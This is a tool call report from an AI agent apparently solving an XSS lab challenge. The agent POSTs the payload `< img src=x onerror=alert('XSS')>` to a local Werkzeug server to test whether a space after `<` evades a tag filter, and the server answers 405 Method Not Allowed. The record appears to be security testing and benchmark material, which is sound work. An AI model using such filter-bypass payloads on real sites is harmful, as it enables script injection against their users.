# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-1-4
- **Identifier**: test_post_method_xss
- **Call ID**: 3KYQ1N9I4zxRF8AT9MOAwwUQFPi

## Parameters

Parameter generation took **58.79s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "test_post_method_xss",
  "params": {
    "url": "http://127.0.0.1:32801/page",
    "method": "POST",
    "post-params": "name=< img src=x onerror=alert('XSS')>",
    "timeout": 10,
    "show-request": "yes"
  },
  "call_expectations": "~5s, success when response shows different behavior from GET path - specifically if space between < and img bypasses tag filter, or if POST processing avoids the TypeError entirely"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: name=< img src=x onerror=alert('XSS')>
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32801/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32801/page)
[info] request packet (298 bytes):
POST /page HTTP/1.1
Host: 127.0.0.1:32801
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 54
Content-Type: application/x-www-form-urlencoded

name=%3C+img+src%3Dx+onerror%3Dalert%28%27XSS%27%29%3E
[info] remote 127.0.0.1:32801 is open
[info] dns: 110ns, connect: 267.823µs, server: 3.451177ms, total: 4.759985ms
[info] response: HTTP/1.0 405 METHOD NOT ALLOWED (body size: 178)
[info] request packet [size:298] saved to /home/djx/yakit-projects/temp/http-request-4013051124.txt
[info] response packet [size:376] saved to /home/djx/yakit-projects/temp/http-response-3632661596.txt
[info] response packet (376 bytes):
HTTP/1.0 405 METHOD NOT ALLOWED
Content-Type: text/html; charset=utf-8
Allow: HEAD, OPTIONS, GET
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Tue, 08 Dec 2026 15:17:48 GMT
Content-Length: 178

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>405 Method Not Allowed</title>
<h1>Method Not Allowed</h1>
<p>The method is not allowed for the requested URL.</p>

``````````

## STDERR

(empty)
